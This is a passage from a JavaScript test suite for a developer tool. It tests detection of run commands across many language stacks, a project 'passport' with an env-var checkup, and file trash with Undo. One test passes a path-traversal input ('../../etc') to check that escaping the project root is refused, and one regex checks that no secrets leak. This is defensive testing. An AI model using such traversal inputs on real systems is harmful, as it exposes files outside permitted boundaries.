    sure('go root main', rb({ hasGoMod: true, goMainDirs: ['.'] }), 'go mod download', 'go run .')
    sure('go cmd main', rb({ hasGoMod: true, goMainDirs: ['cmd/server'] }), 'go mod download', 'go run ./cmd/server')
    guessed('go several mains', rb({ hasGoMod: true, goMainDirs: ['cmd/api', 'cmd/worker'] }), 'go run ./cmd/api')
    noStart('go library', rb({ hasGoMod: true, goMainDirs: [] }))
    // Rust
    sure('rust bin', rb({ hasCargoToml: true, cargoHasBin: true }), 'cargo build', 'cargo run')
    const ws = rb({ hasCargoToml: true, cargoHasBin: false, cargoWorkspace: true })
    guessed('rust workspace', ws, 'cargo run')
    if (!/-p <name>/.test(startOf(ws).detail)) throw new Error('rust workspace guess should mention -p: ' + startOf(ws).detail)
    guessed('rust no-bin', rb({ hasCargoToml: true, cargoHasBin: false }), 'cargo run')
    // PHP
    sure('laravel', rb({ hasComposerJson: true, hasArtisan: true, phpEntry: 'public/index.php' }), 'composer install', 'php artisan serve')
    guessed('php public/', rb({ hasComposerJson: true, phpEntry: 'public/index.php' }), 'php -S localhost:8000 -t public')
    guessed('php index', rb({ hasComposerJson: true, phpEntry: 'index.php' }), 'php -S localhost:8000')
    noStart('php library', rb({ hasComposerJson: true }))
    // Ruby
    sure('rails', rb({ hasGemfile: true, hasRails: true, hasRackup: true }), 'bundle install', 'bin/rails server')
    guessed('rack', rb({ hasGemfile: true, hasRackup: true }), 'bundle exec rackup')
    noStart('ruby gem', rb({ hasGemfile: true }))
    // Java: Spring Boot is THE command only when its plugin is detected; otherwise a guess / nothing.
    sure('maven spring plugin', rb({ hasPomXml: true, springBoot: 'plugin' }), 'mvn compile', 'mvn spring-boot:run')
    sure('maven wrapper', rb({ hasPomXml: true, springBoot: 'plugin', javaWrapper: true }), './mvnw compile', './mvnw spring-boot:run')
    sure('maven wrapper windows', rb({ hasPomXml: true, springBoot: 'plugin', javaWrapper: true, isWindows: true }), 'mvnw.cmd compile', 'mvnw.cmd spring-boot:run')
    guessed('maven spring mentioned', rb({ hasPomXml: true, springBoot: 'mentioned' }), 'mvn spring-boot:run')
    noStart('plain maven', rb({ hasPomXml: true }))
    sure('gradle spring plugin', rb({ hasGradle: true, springBoot: 'plugin', javaWrapper: true }), './gradlew build', './gradlew bootRun')
    guessed('gradle spring mentioned', rb({ hasGradle: true, springBoot: 'mentioned' }), 'gradle bootRun')
    sure('gradle application', rb({ hasGradle: true, gradleApplication: true }), 'gradle build', 'gradle run')
    noStart('plain gradle', rb({ hasGradle: true }))
    // .NET
    sure('dotnet root app', rb({ dotnetProjects: [{ path: 'App.csproj', runnable: true }] }), 'dotnet restore', 'dotnet run')
    sure('dotnet sln one app', rb({ hasSln: true, dotnetProjects: [{ path: 'src/Api.csproj', runnable: true }, { path: 'lib/Core.csproj', runnable: false }] }), 'dotnet restore', 'dotnet run --project src/Api.csproj')
    sure('dotnet spaced path', rb({ hasSln: true, dotnetProjects: [{ path: 'My App/My App.csproj', runnable: true }] }), 'dotnet restore', 'dotnet run --project "My App/My App.csproj"')
    guessed('dotnet several apps', rb({ hasSln: true, dotnetProjects: [{ path: 'a/A.csproj', runnable: true }, { path: 'b/B.csproj', runnable: true }] }), 'dotnet run --project a/A.csproj')
    // Review fix: a solution whose projects weren't found gets NO start command — a bare `dotnet run`
    // needs a project file in the folder, so offering it (even as a guess) could only fail.
    noStart('dotnet sln only', rb({ hasSln: true, dotnetProjects: [] }))
    // Review fix: a bare `dotnet restore` only works with exactly ONE project/solution file at the top.
    const restoreOf = (r) => cmds(r).find((c) => c.startsWith('dotnet restore'))
    if (restoreOf(rb({ hasSln: true, dotnetSolutions: ['App.sln'], dotnetProjects: [{ path: 'App.csproj', runnable: true }] })) !== 'dotnet restore App.sln') throw new Error('sln + root project: restore must name the solution')
    if (restoreOf(rb({ dotnetProjects: [{ path: 'Api/Api.csproj', runnable: true }] })) !== 'dotnet restore Api/Api.csproj') throw new Error('no top-level project/solution: restore must name the project')
    const twoSln = rb({ hasSln: true, dotnetSolutions: ['A.sln', 'B.sln'], dotnetProjects: [] })
    if (restoreOf(twoSln) !== 'dotnet restore' || !/which one to use/.test(twoSln.steps.find((s) => s.kind === 'install').detail)) throw new Error('ambiguous restore must say so: ' + JSON.stringify(twoSln.steps))
    // Review fix: `go run .` + sentence period read as "go run .." (a different command).
    const goVerdict = rb({ hasGoMod: true, goMainDirs: ['.'] }).verdict
    if (goVerdict.includes('go run ..') || !goVerdict.endsWith('go run .')) throw new Error('verdict must not double the dot after `go run .`: ' + goVerdict)
    // Review fix: a lone Python script does not outrank another stack's real manifest…
    const goPyScript = rb({ hasGoMod: true, goMainDirs: ['.'], pythonEntry: 'main.py' })
    if (!cmds(goPyScript).includes('go run .') || cmds(goPyScript).some((c) => /python/.test(c))) throw new Error('go.mod must beat a stray main.py: ' + JSON.stringify(goPyScript.steps))
    // Review fix: a Jekyll site (Gemfile + _config.yml) gets a hedged guess; Rails still wins.
    guessed('jekyll', rb({ hasGemfile: true, hasJekyll: true, isStaticHtml: true }), 'bundle exec jekyll serve')
    sure('rails over jekyll', rb({ hasGemfile: true, hasRails: true, hasJekyll: true }), 'bundle install', 'bin/rails server')
    noStart('dotnet library', rb({ dotnetProjects: [{ path: 'Lib.csproj', runnable: false }] }))
    // Compose-only: docker compose up, with a "make sure Docker is running" step that does NOT claim
    // Docker is missing or present (we never probe) and keeps it off green.
    const comp = rb({ composeFile: 'docker-compose.yml' })
    const compStart = startOf(comp)
    if (!compStart || compStart.command !== 'docker compose up' || compStart.guess || !/docker-compose\.yml/.test(compStart.detail)) throw new Error('compose-only start wrong: ' + JSON.stringify(comp.steps))
    const dockerStep = comp.steps.find((s) => /Docker is running/.test(s.title))
    if (!dockerStep || dockerStep.severity !== 'setup' || dockerStep.command || !/hasn't checked/.test(dockerStep.detail) || /not installed|is installed\b/.test(dockerStep.detail.replace("hasn't checked whether Docker is installed", ''))) throw new Error('compose-only must hedge about Docker, not assert: ' + JSON.stringify(dockerStep))
    if (comp.ready !== 'setup-needed') throw new Error('compose-only must not be green: ' + comp.ready)
    // Compose beside another manifest is NOT compose-only: the manifest's stack drives.
    if (cmds(rb({ composeFile: 'compose.yaml', hasGoMod: true, goMainDirs: ['.'] })).includes('docker compose up')) throw new Error('compose + go.mod must stay Go, not docker compose up')
    if (cmds(rb({ composeFile: 'compose.yaml', hasRequirementsTxt: true, pythonEntry: 'main.py' })).includes('docker compose up')) throw new Error('compose + Python must stay Python')
    // A manifest beats a stray index.html (previously: "Static site — just open index.html").
    const phpHtml = rb({ hasComposerJson: true, hasArtisan: true, isStaticHtml: true })
    if (/Static site/.test(phpHtml.verdict) || !cmds(phpHtml).includes('php artisan serve')) throw new Error('a manifest must beat a stray index.html: ' + JSON.stringify(phpHtml))
    // Missing toolchains are never asserted anywhere (we don't probe).
    for (const r of [rb({ hasGoMod: true, goMainDirs: ['.'] }), rb({ hasCargoToml: true }), rb({ hasComposerJson: true }), rb({ hasGemfile: true }), rb({ hasPomXml: true }), rb({ hasSln: true }), comp])
      for (const s of r.steps) if (/\b(is|are)(n't| not) installed|not found|missing\b/i.test(s.title + ' ' + s.detail) || s.severity === 'blocker') throw new Error('must not assert a missing toolchain: ' + JSON.stringify(s))

    // Node stays primary when package.json exists: same commands as without the other manifest, plus ONE
    // command-less note (so a Laravel/Rails back-end isn't silently ignored and can't become THE command).
    const nodeOnly = buildRunbook({ ...base, hasPackageJson: true, hasLockfile: true, scripts: { dev: 'vite' } })
    const nodeLaravel = buildRunbook({ ...base, hasPackageJson: true, hasLockfile: true, scripts: { dev: 'vite' }, hasComposerJson: true, hasArtisan: true, composeFile: 'docker-compose.yml' })
    if (JSON.stringify(cmds(nodeLaravel)) !== JSON.stringify(['npm install', 'npm run dev']) || nodeLaravel.verdict !== nodeOnly.verdict || nodeLaravel.ready !== nodeOnly.ready) throw new Error('package.json must keep the project Node-primary: ' + JSON.stringify(nodeLaravel))
    const note = nodeLaravel.steps.find((s) => /also has PHP/.test(s.title))
    if (!note || note.command || !/guess/.test(note.detail) || !/php artisan serve/.test(note.detail)) throw new Error('mixed Node+PHP needs a command-less hedged note: ' + JSON.stringify(nodeLaravel.steps))
    if (JSON.stringify(nodeOnly.steps) !== JSON.stringify(nodeLaravel.steps.filter((s) => s !== note))) throw new Error('the Node steps themselves must be unchanged in a mixed project')
    // Python keeps priority over the new stacks (existing behaviour), first-listed stack wins among the new ones.
    const pyGo = rb({ hasRequirementsTxt: true, pythonEntry: 'main.py', hasGoMod: true, goMainDirs: ['.'] })
    if (!cmds(pyGo).includes('pip install -r requirements.txt') || cmds(pyGo).includes('go run .')) throw new Error('Python must stay primary over Go: ' + JSON.stringify(pyGo.steps))
    // Still unknown when nothing is detected — the new fields alone must not invent a project.
    const unk = rb({ goMainDirs: ['.'], cargoHasBin: true, hasArtisan: true, hasRails: true, springBoot: 'plugin', dotnetProjects: [] })
    if (unk.steps.length !== 1 || !/^Couldn't detect/.test(unk.steps[0].title) || unk.ready === 'ready') throw new Error('no manifest must stay "couldn\'t detect": ' + JSON.stringify(unk))

    // ── e2e: real fixture folders through the main-process gatherer ──
    const rbMod = require(path.join(WORKDIR, 'main', 'runbook.js'))
    const indexMod = require(path.join(WORKDIR, 'main', 'index-service.js'))
    let n = 0
    const fixture = async (files) => {
      const dir = path.join(WORKDIR, 'runstack-' + n++)
      for (const [rel, body] of Object.entries(files)) {
        fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true })
        fs.writeFileSync(path.join(dir, rel), body)
      }
      indexMod.buildProjectIndex(dir)
      return rbMod.runbook(dir)
    }
    const goMain = 'package main\n\nfunc main() {}\n'
    sure('e2e go', await fixture({ 'go.mod': 'module x\n\ngo 1.22\n', 'main.go': goMain }), 'go mod download', 'go run .')
    sure('e2e go cmd', await fixture({ 'go.mod': 'module x\n', 'cmd/api/main.go': goMain, 'pkg/lib.go': 'package pkg\n' }), 'go mod download', 'go run ./cmd/api')
    noStart('e2e go lib', await fixture({ 'go.mod': 'module x\n', 'lib.go': 'package x\n\nfunc Main() {}\n', 'lib_test.go': goMain }))
    sure('e2e rust', await fixture({ 'Cargo.toml': '[package]\nname = "x"\nversion = "0.1.0"\n', 'src/main.rs': 'fn main() {}\n' }), 'cargo build', 'cargo run')
    guessed('e2e rust workspace', await fixture({ 'Cargo.toml': '[workspace]\nmembers = ["a", "b"]\n', 'a/Cargo.toml': '[package]\nname = "a"\n', 'a/src/main.rs': 'fn main() {}\n' }), 'cargo run')
    guessed('e2e rust lib', await fixture({ 'Cargo.toml': '[package]\nname = "x"\n# [[bin]]\n', 'src/lib.rs': '' }), 'cargo run')
    guessed('e2e rust two bins', await fixture({ 'Cargo.toml': '[package]\nname = "x"\n', 'src/bin/a.rs': 'fn main() {}\n', 'src/bin/b.rs': 'fn main() {}\n' }), 'cargo run')
    sure('e2e laravel', await fixture({ 'composer.json': '{"require":{"laravel/framework":"^11.0"}}', artisan: '#!/usr/bin/env php\n<?php\n', 'public/index.php': '<?php\n', 'index.html': '<html></html>' }), 'composer install', 'php artisan serve')
    guessed('e2e php', await fixture({ 'composer.json': '{}', 'public/index.php': '<?php\n' }), 'php -S localhost:8000 -t public')
    sure('e2e rails', await fixture({ Gemfile: "source 'https://rubygems.org'\ngem 'rails'\n", 'bin/rails': '#!/usr/bin/env ruby\n', 'config.ru': 'run Rails.application\n' }), 'bundle install', 'bin/rails server')
    guessed('e2e rack', await fixture({ Gemfile: "gem 'sinatra'\n", 'config.ru': 'run App\n' }), 'bundle exec rackup')
    const pom = (inner) => '<project><modelVersion>4.0.0</modelVersion>' + inner + '</project>'
    sure('e2e spring maven', await fixture({ 'pom.xml': pom('<build><plugins><plugin><groupId>org.springframework.boot</groupId><artifactId>spring-boot-maven-plugin</artifactId></plugin></plugins></build>'), mvnw: '#!/bin/sh\n' }), './mvnw compile', './mvnw spring-boot:run')
    guessed('e2e spring maven (dependency only)', await fixture({ 'pom.xml': pom('<!-- <artifactId>spring-boot-maven-plugin</artifactId> --><dependencies><dependency><artifactId>spring-boot-starter-web</artifactId></dependency></dependencies>') }), 'mvn spring-boot:run')
    noStart('e2e plain maven', await fixture({ 'pom.xml': pom('<artifactId>lib</artifactId>') }))
    sure('e2e spring gradle', await fixture({ 'build.gradle': "plugins {\n  id 'java'\n  id 'org.springframework.boot' version '3.3.0'\n}\n", gradlew: '#!/bin/sh\n' }), './gradlew build', './gradlew bootRun')
    guessed('e2e spring gradle (apply false)', await fixture({ 'build.gradle.kts': 'plugins {\n  id("org.springframework.boot") version "3.3.0" apply false\n}\n' }), 'gradle bootRun')
    sure('e2e gradle application', await fixture({ 'build.gradle.kts': 'plugins {\n  application\n}\n' }), 'gradle build', 'gradle run')
    noStart('e2e plain gradle', await fixture({ 'build.gradle': "plugins {\n  id 'java-library'\n}\n// id 'application'\n" }))
    sure('e2e dotnet', await fixture({ 'App.csproj': '<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><OutputType>Exe</OutputType></PropertyGroup></Project>' }), 'dotnet restore', 'dotnet run')
    sure('e2e dotnet sln', await fixture({ 'All.sln': '\n', 'Api/Api.csproj': '<Project Sdk="Microsoft.NET.Sdk.Web"></Project>', 'Core/Core.csproj': '<Project Sdk="Microsoft.NET.Sdk"></Project>' }), 'dotnet restore', 'dotnet run --project Api/Api.csproj')
    noStart('e2e dotnet lib', await fixture({ 'Lib.csproj': '<Project Sdk="Microsoft.NET.Sdk"><!-- <OutputType>Exe</OutputType> --></Project>' }))
    // ── Review regressions (each reproduced as a false "sure" / dead command before the fix) ──
    // A Go library with a `//go:build ignore` generator (package main) is NOT a runnable program.
    noStart('e2e go ignore-tagged generator', await fixture({ 'go.mod': 'module x\n', 'lib.go': 'package x\n', 'gen.go': '//go:build ignore\n\npackage main\n\nfunc main() {}\n' }))
    sure('e2e go ordinary build tag', await fixture({ 'go.mod': 'module x\n', 'main.go': '//go:build linux || darwin\n\n' + goMain }), 'go mod download', 'go run .')
    // A package with src/main.rs AND a [[bin]] elsewhere has two programs → plain `cargo run` is a guess.
    guessed('e2e rust extra [[bin]]', await fixture({ 'Cargo.toml': '[package]\nname = "x"\n[[bin]]\nname = "tool"\npath = "tools/t.rs"\n', 'src/main.rs': 'fn main() {}\n', 'tools/t.rs': 'fn main() {}\n' }), 'cargo run')
    sure('e2e rust [[bin]] naming src/main.rs', await fixture({ 'Cargo.toml': '[package]\nname = "x"\n[[bin]]\nname = "y"\npath = "src/main.rs"\n', 'src/main.rs': 'fn main() {}\n' }), 'cargo build', 'cargo run')
    // A Maven parent/aggregator pom (plugin only under <pluginManagement>) can't run spring-boot:run itself.
    guessed('e2e maven aggregator', await fixture({ 'pom.xml': pom('<packaging>pom</packaging><modules><module>api</module></modules><build><pluginManagement><plugins><plugin><artifactId>spring-boot-maven-plugin</artifactId></plugin></plugins></pluginManagement></build>') }), 'mvn spring-boot:run')
    guessed('e2e maven aggregator with the plugin switched on', await fixture({ 'pom.xml': pom('<packaging>pom</packaging><modules><module>api</module></modules><build><plugins><plugin><artifactId>spring-boot-maven-plugin</artifactId></plugin></plugins></build>') }), 'mvn spring-boot:run')
    guessed('e2e maven pluginManagement only', await fixture({ 'pom.xml': pom('<build><pluginManagement><plugins><plugin><artifactId>spring-boot-maven-plugin</artifactId></plugin></plugins></pluginManagement></build>') }), 'mvn spring-boot:run')
    // Only the wrapper this platform can run counts: a repo with just the other platform's wrapper uses plain mvn.
    const springPlugin = pom('<build><plugins><plugin><artifactId>spring-boot-maven-plugin</artifactId></plugin></plugins></build>')
    sure('e2e wrong-platform wrapper', await fixture({ 'pom.xml': springPlugin, [process.platform === 'win32' ? 'mvnw' : 'mvnw.cmd']: '\n' }), 'mvn compile', 'mvn spring-boot:run')
    sure('e2e gradle application + trailing comment', await fixture({ 'build.gradle': "plugins {\n  id 'application' // run it\n}\n" }), 'gradle build', 'gradle run')
    // The usual .NET layout: projects two folders deep, found through the solution file.
    const slnText = 'Project("{FAE04EC0}") = "Api", "src\\Api\\Api.csproj", "{1}"\nEndProject\nProject("{FAE04EC0}") = "Core", "src\\Core\\Core.csproj", "{2}"\nEndProject\nProject("{FAE04EC0}") = "Gone", "..\\out\\Gone.csproj", "{3}"\nEndProject\n'
    sure('e2e dotnet sln → nested projects', await fixture({ 'App.sln': slnText, 'src/Api/Api.csproj': '<Project Sdk="Microsoft.NET.Sdk.Web"></Project>', 'src/Core/Core.csproj': '<Project Sdk="Microsoft.NET.Sdk"></Project>' }), 'dotnet restore', 'dotnet run --project src/Api/Api.csproj')
    const slnDead = await fixture({ 'App.sln': 'Project("{X}") = "Api", "..\\elsewhere\\Api.csproj", "{1}"\n' })
    noStart('e2e dotnet sln with no findable project', slnDead)
    if (cmds(slnDead).some((c) => /dotnet run/.test(c))) throw new Error('a solution with no project must not offer dotnet run: ' + JSON.stringify(slnDead.steps))
    sure('e2e dotnet sln beside a root project', await fixture({ 'App.sln': '\n', 'App.csproj': "<Project Sdk='Microsoft.NET.Sdk.Web'></Project>" }), 'dotnet restore App.sln', 'dotnet run')
    sure('e2e dotnet project only in a subfolder', await fixture({ 'Api/Api.csproj': '<Project><Sdk Name="Microsoft.NET.Sdk.Web" /></Project>' }), 'dotnet restore Api/Api.csproj', 'dotnet run --project Api/Api.csproj')
    // FOLDERS that merely have manifest-like names are not manifests.
    const dirsLive = await fixture({ 'App.csproj/x': '', 'go.mod/x': '', 'pom.xml/x': '', 'compose.yaml/x': '' })
    if (dirsLive.steps.length !== 1 || !/^Couldn't detect/.test(dirsLive.steps[0].title)) throw new Error('folders named like manifests must stay undetected: ' + JSON.stringify(dirsLive))
    // A Go app with a helper main.py (no Python manifest) is a Go app; a Jekyll site is a hedged guess.
    sure('e2e go + stray main.py', await fixture({ 'go.mod': 'module x\n', 'main.go': goMain, 'main.py': 'print(1)\n' }), 'go mod download', 'go run .')
    guessed('e2e jekyll', await fixture({ Gemfile: "gem 'jekyll'\n", '_config.yml': 'title: x\n', 'index.html': '---\n---\n<html></html>' }), 'bundle exec jekyll serve')
    guessed('e2e rack with a commented-out jekyll', await fixture({ Gemfile: "gem 'sinatra'\n# gem 'jekyll'\n", '_config.yml': 'x: 1\n', 'config.ru': 'run App\n' }), 'bundle exec rackup')
    const compLive = await fixture({ 'compose.yaml': 'services:\n  web:\n    image: nginx\n' })
    if (!startOf(compLive) || startOf(compLive).command !== 'docker compose up' || compLive.ready === 'ready') throw new Error('e2e compose-only wrong: ' + JSON.stringify(compLive))
    // e2e mixed: a Laravel app with a front-end package.json stays Node-primary.
    const mixedLive = await fixture({ 'package.json': JSON.stringify({ scripts: { dev: 'vite' }, dependencies: {} }), 'package-lock.json': '{}', 'composer.json': '{}', artisan: '<?php\n', 'docker-compose.yml': 'services: {}\n' })
    const mixedCmds = cmds(mixedLive)
    if (!mixedCmds.includes('npm run dev') || mixedCmds.includes('composer install') || mixedCmds.includes('php artisan serve') || mixedCmds.includes('docker compose up')) throw new Error('e2e mixed must stay Node-primary: ' + JSON.stringify(mixedLive))
    if (!mixedLive.steps.some((s) => /also has PHP/.test(s.title) && !s.command)) throw new Error('e2e mixed needs the PHP note: ' + JSON.stringify(mixedLive.steps))
    // e2e unknown: a folder of unrelated files is still "couldn't detect".
    const unkLive = await fixture({ 'notes.txt': 'hello\n', 'Makefile': 'all:\n' })
    if (unkLive.ready === 'ready' || !/^Couldn't detect/.test(unkLive.steps[0].title)) throw new Error('e2e unknown must stay undetected: ' + JSON.stringify(unkLive))
    return 'go(root/cmd/several/lib) rust(bin/workspace/lib) php(laravel/guess) ruby(rails/rack) java(maven+gradle spring plugin vs mentioned, wrapper) .net(root/sln/several/lib) compose-only; guess≠green; no toolchain claims; node+python primary kept; ' + n + ' e2e fixtures'
  })

  await step('App Passport: built-with/starts-at/stores + handoff (names-only) + settings checkup + typo hint', async () => {
    const pp = require(path.join(WORKDIR, 'shared', 'passport.js'))
    const ap = require(path.join(WORKDIR, 'shared', 'actionplan.js'))
    const indexService = require(path.join(WORKDIR, 'main', 'index-service.js'))
    // --- PURE folds (hand-built brain) ---
    const brain = {
      stack: { frameworks: ['React', 'Vite'], languages: { ts: 30, tsx: 10, css: 5 }, packageManagers: ['npm'] },
      entryPoints: ['src/main.tsx'],
      graph: { nodes: [], edges: [], externalDeps: [] },
      dbSchema: [{ source: 'prisma/schema.prisma', models: ['Customer', 'Order'] }],
      envVars: [
        { name: 'DATABASE_URL', referenced: true, declared: false },
        { name: 'PORT', referenced: true, declared: true },
        { name: 'SMTP_SERVER', referenced: false, declared: true },
        { name: 'SMTP_HOST', referenced: true, declared: false }
      ],
      hotspots: [], generatedAt: 0, partial: false
    }
    const passport = pp.buildPassport(brain)
    if (!passport.builtWith.includes('React') || !passport.builtWith.includes('TypeScript') || !passport.builtWith.includes('npm')) throw new Error('builtWith missing framework/language/pm: ' + JSON.stringify(passport.builtWith))
    // Friendly language names, deduped — ts+tsx fold to ONE "TypeScript", never the techy "ts"/"tsx".
    if (passport.builtWith.includes('ts') || passport.builtWith.includes('tsx')) throw new Error('builtWith must show a friendly language name, not a file extension: ' + JSON.stringify(passport.builtWith))
    if (passport.builtWith.filter((x) => x === 'TypeScript').length !== 1) throw new Error('ts and tsx must fold to exactly one TypeScript')
    if (!passport.startsAt.includes('src/main.tsx')) throw new Error('startsAt missing entry point')
    if (!(passport.stores.includes('Customer') && passport.stores.includes('Order'))) throw new Error('stores missing db models')
    // Review fix (high): stores must DEDUP across dbSchema sources — a Prisma project's migration .sql
    // re-declares the same models, so a naive flatMap would list every record type twice.
    const dupStores = pp.buildPassport({ ...brain, dbSchema: [{ source: 'prisma/schema.prisma', models: ['Customer', 'Order'] }, { source: '*.sql', models: ['Customer', 'Order', 'Invoice'] }] }).stores
    if (dupStores.length !== 3 || new Set(dupStores.map((s) => s.toLowerCase())).size !== 3) throw new Error('stores must dedup across prisma+sql sources: ' + JSON.stringify(dupStores))
    if (!(dupStores.includes('Customer') && dupStores.includes('Order') && dupStores.includes('Invoice'))) throw new Error('dedup must keep every distinct model')
    // A pure-frontend project (no frameworks/db) → empty rows, never the word "unknown"; null-safe.
    const empty = pp.buildPassport({ stack: { frameworks: [], languages: {}, packageManagers: [] }, entryPoints: [], graph: { nodes: [], edges: [], externalDeps: [] }, dbSchema: [], envVars: [], hotspots: [], generatedAt: 0, partial: false })
    if (empty.builtWith.length || empty.startsAt.length || empty.stores.length) throw new Error('an empty project must yield empty rows, not "unknown"')
    if (pp.buildPassport(null).builtWith.length) throw new Error('null brain must not throw')
    // --- Handoff: passport facts + the action plan, NAMES ONLY ---
    const plan = ap.buildActionPlan({ security: { ok: false, verdict: '', filesScanned: 1, findings: [{ severity: 'critical', file: 'a', line: 1, message: 'x' }] } })
    const handoff = pp.buildHandoff(passport, plan)
    if (!/Built with:/.test(handoff) || !/React/.test(handoff)) throw new Error('handoff missing passport facts')
    if (!handoff.includes(plan.summary)) throw new Error('handoff missing action-plan summary')
    if (!plan.items.every((it) => handoff.includes(it.title))) throw new Error('handoff missing an action-item title')
    if (/AKIA|=\s*["'][^"']{8,}/.test(handoff)) throw new Error('handoff must be names-only, never a secret value')
    // --- Settings checkup + advisory typo hint ---
    const c = pp.settingsCheckup(brain.envVars)
    if (!c.needed.includes('DATABASE_URL') || !c.needed.includes('SMTP_HOST')) throw new Error('needed must include referenced-but-undeclared vars')
    if (!c.ok.includes('PORT')) throw new Error('ok must include referenced+declared')
    const smtp = c.unused.find((u) => u.name === 'SMTP_SERVER')
    if (!smtp) throw new Error('SMTP_SERVER must be classified unused (declared, not referenced)')
    if (smtp.hint !== 'SMTP_HOST') throw new Error('unused SMTP_SERVER should hint at the needed SMTP_HOST (server≈host synonym): ' + JSON.stringify(smtp))
    if (pp.nearMatch('FOO', ['BARBAZ']) !== null) throw new Error('nearMatch must return null when nothing is close (no false hint)')
    if (pp.nearMatch('DATABASE_UR', ['DATABASE_URL']) !== 'DATABASE_URL') throw new Error('nearMatch should catch a single-char typo (missing L)')
    // Review fix (medium/low): the family hint fires ONLY for synonym tails — distinct same-prefix
    // SIBLINGS (host vs port, url vs pool) must NOT get a misleading "possible match".
    if (pp.nearMatch('SMTP_PORT', ['SMTP_HOST']) !== null) throw new Error('SMTP_PORT vs SMTP_HOST are distinct settings — no false hint')
    if (pp.nearMatch('DATABASE_POOL', ['DATABASE_URL']) !== null) throw new Error('DATABASE_POOL vs DATABASE_URL are distinct settings — no false hint')
    if (pp.nearMatch('SMTP_USER', ['SMTP_HOST']) !== null) throw new Error('SMTP_USER vs SMTP_HOST are distinct settings — no false hint')
    // ...but a genuine synonym wrong-name IS caught (server/host, url/dsn).
    if (pp.nearMatch('DATABASE_DSN', ['DATABASE_URL']) !== 'DATABASE_URL') throw new Error('DATABASE_DSN should hint at DATABASE_URL (dsn≈url synonym)')
    // --- e2e: the ALREADY-WIRED projectBrain feeds buildPassport, fully offline ---
    const fx = path.join(WORKDIR, 'passportfx')
    fs.mkdirSync(path.join(fx, 'src'), { recursive: true })
    fs.mkdirSync(path.join(fx, 'prisma'), { recursive: true })
    fs.writeFileSync(path.join(fx, 'package.json'), JSON.stringify({ dependencies: { react: '^18' } }))
    fs.writeFileSync(path.join(fx, 'src', 'main.tsx'), 'const u = process.env.DATABASE_URL\nexport default u\n')
    fs.writeFileSync(path.join(fx, 'prisma', 'schema.prisma'), 'model Customer {\n  id Int @id\n}\nmodel Order {\n  id Int @id\n}\n')
    indexService.buildProjectIndex(fx)
    const liveBrain = await indexService.projectBrain(fx)
    const livePassport = pp.buildPassport(liveBrain)
    if (!livePassport.stores.includes('Customer') || !livePassport.stores.includes('Order')) throw new Error('e2e: projectBrain→buildPassport must surface prisma models: ' + JSON.stringify(livePassport))
    if (!livePassport.builtWith.includes('TypeScript') || livePassport.builtWith.includes('tsx')) throw new Error('e2e: the real brain (.tsx entry) must fold to friendly TypeScript: ' + JSON.stringify(livePassport.builtWith))
    return 'passport folds brain (built-with/starts-at/stores, empty≠unknown); handoff bundles facts+plan names-only; checkup needed/ok/unused + family typo hint; e2e projectBrain→passport'
  })

  await step('Wave 21 Put-It-Back (real I/O): previewPath counts + caps, trashPath snapshots for Undo', async () => {
    const fsSvc = require(path.join(WORKDIR, 'main', 'fs-service.js'))
    const undo = require(path.join(WORKDIR, 'main', 'undo.js'))
    const root = fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'atomic-del-'))
    try {
      // A small tree: 3 files at the top, 2 more one level down, plus a node_modules we must NOT walk.
      fs.writeFileSync(path.join(root, 'a.txt'), 'hello')
      fs.writeFileSync(path.join(root, 'b.txt'), 'world!')
      fs.mkdirSync(path.join(root, 'sub'))
      fs.writeFileSync(path.join(root, 'sub', 'c.txt'), 'x')
      fs.writeFileSync(path.join(root, 'sub', 'd.txt'), 'y')
      fs.mkdirSync(path.join(root, 'sub', 'node_modules'))
      for (let i = 0; i < 50; i++) fs.writeFileSync(path.join(root, 'sub', 'node_modules', `n${i}.js`), '//')
      const one = fsSvc.previewPath(root, 'a.txt')
      if (one.isDir || one.files !== 1 || one.bytes !== 5) throw new Error('single file preview wrong: ' + JSON.stringify(one))
      const dir = fsSvc.previewPath(root, 'sub')
      if (!dir.isDir || dir.files !== 2) throw new Error('a folder must count its own files but NOT walk node_modules: ' + JSON.stringify(dir))
      // node_modules is counted but never walked, so the totals are LOWER BOUNDS — the preview must say
      // so rather than print a confident count that is orders of magnitude short.
      if (!dir.capped) throw new Error('a folder holding an unwalked node_modules must report capped')
      const plain = path.join(root, 'plain')
      fs.mkdirSync(plain)
      fs.writeFileSync(path.join(plain, 'only.txt'), 'x')
      const plainP = fsSvc.previewPath(root, 'plain')
      if (plainP.capped || plainP.files !== 1) throw new Error('an ordinary small folder must report an EXACT count: ' + JSON.stringify(plainP))
      // An unreadable folder must never collapse into the confident "this folder is empty".
      if (process.platform !== 'win32') {
        // chmod does not restrict reads on Windows, so this case can only be exercised on POSIX.
        const locked = path.join(root, 'locked')
        fs.mkdirSync(locked)
        fs.writeFileSync(path.join(locked, 'secret.txt'), 'x')
        fs.chmodSync(locked, 0o000)
        try {
          const lockedP = fsSvc.previewPath(root, 'locked')
          if (!lockedP.capped) throw new Error('an unreadable folder must report capped, never "empty"')
        } finally {
          fs.chmodSync(locked, 0o755)
        }
      }
      // Escaping the project root is refused by safeResolve, and a missing path is calm.
      const escaped = fsSvc.previewPath(root, '../../etc')
      if (escaped.files !== 0 || escaped.isDir) throw new Error('a path outside the project must yield nothing: ' + JSON.stringify(escaped))
      const missing = fsSvc.previewPath(root, 'nope.txt')
      if (missing.files !== 0) throw new Error('a missing path must be calm, not a throw')
      // The cap must trip on a genuinely big folder and REPORT itself.
      const big = path.join(root, 'big')
      fs.mkdirSync(big)
      for (let i = 0; i < 600; i++) fs.writeFileSync(path.join(big, `f${i}.txt`), 'z')
      const bigP = fsSvc.previewPath(root, 'big')
      if (!bigP.capped) throw new Error('600 files must trip the cap and say so')
      if (bigP.files > 501) throw new Error('the walk must STOP at the cap, not count everything: ' + bigP.files)
      // trashPath snapshots a single text file first, so the app's OWN Undo can bring it back.
      // Use a UNIQUE name so we can remove our own entry from the real Trash afterwards and leave the
      // user's machine exactly as we found it (this suite must not accumulate junk on every run).
      const uniq = `atomic-trash-test-${process.pid}-${cleanupCounter++}.txt`
      fs.writeFileSync(path.join(root, uniq), 'hello')
      const before = undo.history().length
      const res = await fsSvc.trashPath(root, uniq)
      if (!res.ok || !res.trashed) throw new Error('trashPath should succeed on a normal file: ' + JSON.stringify(res))
      if (fs.existsSync(path.join(root, uniq))) throw new Error('the file should be gone from the project')
      if (undo.history().length !== before + 1) throw new Error('a trashed text file must be snapshotted for Undo')
      const restored = undo.undo()
